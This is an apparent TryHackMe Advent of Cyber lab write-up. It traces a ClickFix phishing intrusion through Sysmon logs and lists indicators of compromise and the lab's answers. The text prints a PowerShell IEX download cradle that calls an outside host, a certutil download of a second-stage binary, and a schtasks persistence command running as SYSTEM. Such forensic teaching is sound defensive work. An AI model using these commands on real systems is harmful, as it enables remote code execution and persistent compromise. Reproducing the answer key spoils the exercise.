# TryHackMe — Advent of Cyber (Day 18): Homemade (Living Off the Land & Sysmon)

> [!NOTE]
> **Key Takeaway**
>
> Reconstructed a multi-stage Living Off the Land (LOTL) intrusion on `WAREVILLE-DSKTP-007` using Sysmon Event IDs 1, 3, and 11 with zero antivirus alerts. A **ClickFix** fake-CAPTCHA phishing page (`wareville-rewards.net`) tricked the user into running a hidden Base64-encoded PowerShell command via `Win + R` (`explorer.exe` -> `powershell.exe`), which executed `update.ps1` directly in memory using `IEX`. From PID `5624`, the script abused `certutil.exe -urlcache -split -f` to stage `C:\Windows\stage2.exe` and `schtasks.exe` to register a masqueraded `WindowsUpdateCheck` scheduled task running at logon as `SYSTEM`.

---

## Scenario Overview

An EDR alert fired for unusual outbound network activity from `WAREVILLE-DSKTP-007`, a workstation belonging to control-room technician Marge Reeves—with zero preceding antivirus alerts. Because Marge ran as local `Administrator`, the GET Bandits' payload immediately gained high-integrity execution using only signed, built-in Windows utilities (**LOLBins**).

Our objective is to walk backward through three Sysmon `.evtx` log files on the Desktop and reconstruct the full attack chain:
1. Understand why Living Off the Land (LOTL) evades signature-based AV and identify the **LOLBAS** reference project.
2. Analyze `task3-logs.evtx` (Event IDs 1 and 3) to uncover the ClickFix execution and decode the PowerShell payload.
3. Analyze `task4-logs.evtx` (Event IDs 1, 3, and 11) to trace the `certutil.exe` second-stage download.
4. Analyze `task5-logs.evtx` (Event ID 1) to identify the `schtasks.exe` persistence mechanism and its execution context.

![aoc-day18-attack-chain-overview](../assets/aoc-day18-attack-chain-overview.jpg)

```mermaid
flowchart LR
    A["Phishing / ClickFix<br/>wareville-rewards.net"] --> B["Stage 1: PowerShell<br/>explorer.exe -> powershell.exe (PID 5624)"]
    B --> C["In-Memory Stager<br/>IEX DownloadString update.ps1"]
    C --> D["Stage 2: certutil.exe (PID 5764)<br/>-urlcache -split -f -> C:\\Windows\\stage2.exe"]
    C --> E["Persistence: schtasks.exe<br/>WindowsUpdateCheck (onlogon, SYSTEM)"]
```

---

## Task 2 — What is Living Off the Land?

No custom malware was dropped on disk for the initial intrusion. Every binary used was already present on Windows, digitally signed by Microsoft, and regularly used by system administrators.

- **Traditional AV blind spot:** Signature-based AV checks *"is this file known-bad?"* instead of *"is this known-good tool being abused?"*
- **Reference project:** The **[LOLBAS](https://lolbas-project.github.io/)** project catalogs Windows binaries (LOLBins) with documented abuse techniques. Its Unix/Linux counterpart is **[GTFOBins](https://gtfobins.org/)**.

---

## Task 3 — From Phishing to LOTL Execution (`task3-logs.evtx`)

### Initial Access: ClickFix Fake CAPTCHA
Marge received a phishing email referencing a "Winter Paid Leave Program" linking to `wareville-rewards.net`. The page displayed a fake CAPTCHA asking her to *"Verify you are human"*.

![aoc-day18-fake-captcha](../assets/aoc-day18-fake-captcha.png)

Clicking the checkbox silently ran JavaScript that copied a PowerShell command to the clipboard and presented **"Additional verification required"** instructions telling her to press `Win + R`, `Ctrl + V`, and `Enter`.

![aoc-day18-clickfix-instructions](../assets/aoc-day18-clickfix-instructions.png)

Because Marge uses the local `Administrator` account for daily work, the Windows Run dialog displayed an administrative privilege shield when launching the pasted command:

![aoc-day18-run-dialog-powershell](../assets/aoc-day18-run-dialog-powershell.jpg)

### Step 1: Sysmon Event ID 1 — Process Creation
Opening `task3-logs.evtx` shows `PowerShell.exe` launched with obfuscation and stealth flags:

![aoc-day18-sysmon-eid1-powershell](../assets/aoc-day18-sysmon-eid1-powershell.jpg)

Key fields from the event:
- **CommandLine:** `"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -nop -w hidden -ec aQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAn...`
- **User:** `WAREVILLE-DSKTP\Administrator`
- **IntegrityLevel:** `High`
- **ParentProcessId:** `4544`
- **ParentImage:** `C:\Windows\explorer.exe`

Decoding the Base64 string (UTF-16LE / code page 1200 in CyberChef) reveals the fileless download cradle:

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

- **`-nop`:** Skips loading the PowerShell profile.
- **`-w hidden`:** Hides the console window from the user.
- **`-ec`:** Short for `-EncodedCommand`, hiding the payload from casual inspection and naive string matching.
- **`IEX` (`Invoke-Expression`):** Executes the downloaded script directly in memory without writing `update.ps1` to disk.

### Step 2: Sysmon Event ID 3 — Network Connection
The same PowerShell process (PID `5624`) immediately initiated an outbound HTTP connection:

![aoc-day18-sysmon-eid3-powershell](../assets/aoc-day18-sysmon-eid3-powershell.png)

- **UtcTime:** `2026-07-23 12:24:33.938`
- **Image:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (PID `5624`)
- **SourceIp / Port:** `10.82.79.212:49697`
- **DestinationIp / Port:** `179.197.236.7:80` (`http`)
- **DestinationHostname:** `srv1849555.hstgr.cloud`

---

## Task 4 — Downloading Files with LOLBins (`task4-logs.evtx`)

The in-memory `update.ps1` script pivoted to `certutil.exe`—a built-in Windows certificate utility—to fetch the second-stage executable.

### Step 1: Sysmon Event ID 1 — Process Creation
![aoc-day18-sysmon-eid1-certutil](../assets/aoc-day18-sysmon-eid1-certutil.jpg)

- **CommandLine:** `"C:\Windows\system32\certutil.exe" -urlcache -split -f hxxp://179[.]197[.]236[.]7/stage2.exe C:\Windows\stage2.exe`
- **ParentProcessId:** `5624`
- **ParentImage:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
- **User:** `WAREVILLE-DSKTP\Administrator` (`IntegrityLevel: High`)

The abused flag combination **`-urlcache -split -f`** repurposes certificate URL caching to download and force-overwrite a file from a remote HTTP server straight to disk.

### Step 2: Sysmon Event ID 3 — Network Connection
![aoc-day18-sysmon-eid3-certutil](../assets/aoc-day18-sysmon-eid3-certutil.png)

- **UtcTime:** `2026-07-23 12:24:34.469`
- **Image:** `C:\Windows\System32\certutil.exe` (PID `5764`)
- **SourceIp / Port:** `10.82.79.212:49698`
- **DestinationIp / Port:** `179.197.236.7:80` (`http`)
- **DestinationHostname:** `srv1849555.hstgr.cloud`

### Step 3: Sysmon Event ID 11 — File Create
![aoc-day18-sysmon-eid11-stage2](../assets/aoc-day18-sysmon-eid11-stage2.png)

- **UtcTime:** `2026-07-23 12:24:42.121`
- **ProcessId:** `5764` (`certutil.exe`)
- **TargetFilename:** `C:\Windows\stage2.exe`
- **User:** `WAREVILLE-DSKTP\Administrator`

This confirms the second-stage binary was written to `C:\Windows\stage2.exe`.

---

## Task 5 — Keeping Access Using LOLBins (`task5-logs.evtx`)

To survive reboots and process cleanup, the attacker used `schtasks.exe` to register a persistent scheduled task disguised to look like a legitimate Windows update check.

### Sysmon Event ID 1 — Process Creation
![aoc-day18-sysmon-eid1-schtasks](../assets/aoc-day18-sysmon-eid1-schtasks.jpg)

- **CommandLine:** `"C:\Windows\system32\schtasks.exe" /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f`
- **ParentProcessId:** `5624`
- **ParentImage:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
- **User:** `WAREVILLE-DSKTP\Administrator` (`IntegrityLevel: High`)

Breaking down the arguments:
- `/create` — Creates a new scheduled task.
- `/sc onlogon` — Triggers whenever a user logs on.
- `/tn WindowsUpdateCheck` — Masquerades as a legitimate Windows update task name.
- `/tr C:\Windows\stage2.exe` — Runs the staged second-stage payload.
- `/ru SYSTEM` — Executes in the highest local privilege context (`NT AUTHORITY\SYSTEM`).
- `/f` — Forces creation without prompting or failing if a task with that name already exists.

---

## Summary of Indicators of Compromise (IOCs)

| Category | Indicator |
|---|---|
| Phishing domain | `wareville-rewards[.]net` |
| C2 / Staging IP | `179[.]197[.]236[.]7` (TCP `80`, HTTP) |
| C2 Hostname | `srv1849555[.]hstgr[.]cloud` |
| Stage 1 URL | `hxxp://179[.]197[.]236[.]7/update.ps1` |
| Stage 2 URL | `hxxp://179[.]197[.]236[.]7/stage2.exe` |
| Dropped file | `C:\Windows\stage2.exe` |
| Persistence task | `WindowsUpdateCheck` (`/sc onlogon`, `/ru SYSTEM`) |
| Key PIDs | `4544` (`explorer.exe`) -> `5624` (`powershell.exe`) -> `5764` (`certutil.exe`) & `schtasks.exe` |

---

## Summary of Answers

| Question | Answer |
|---|---|
| Project cataloging Windows LOLBins and abuse techniques | `LOLBAS` |
| Parent process of `powershell.exe` in Sysmon log | `explorer.exe` |
| URL decoded from the Base64 PowerShell command | `http://179.197.236.7/update.ps1` |
| PowerShell command used to execute the script in memory | `IEX` |
| Abused `certutil.exe` flag combination | `-urlcache -split -f` |
| Disk path where `stage2.exe` was written | `C:\Windows\stage2.exe` |
| Native Windows utility used for persistence | `schtasks.exe` |
| User context the scheduled task runs as | `SYSTEM` |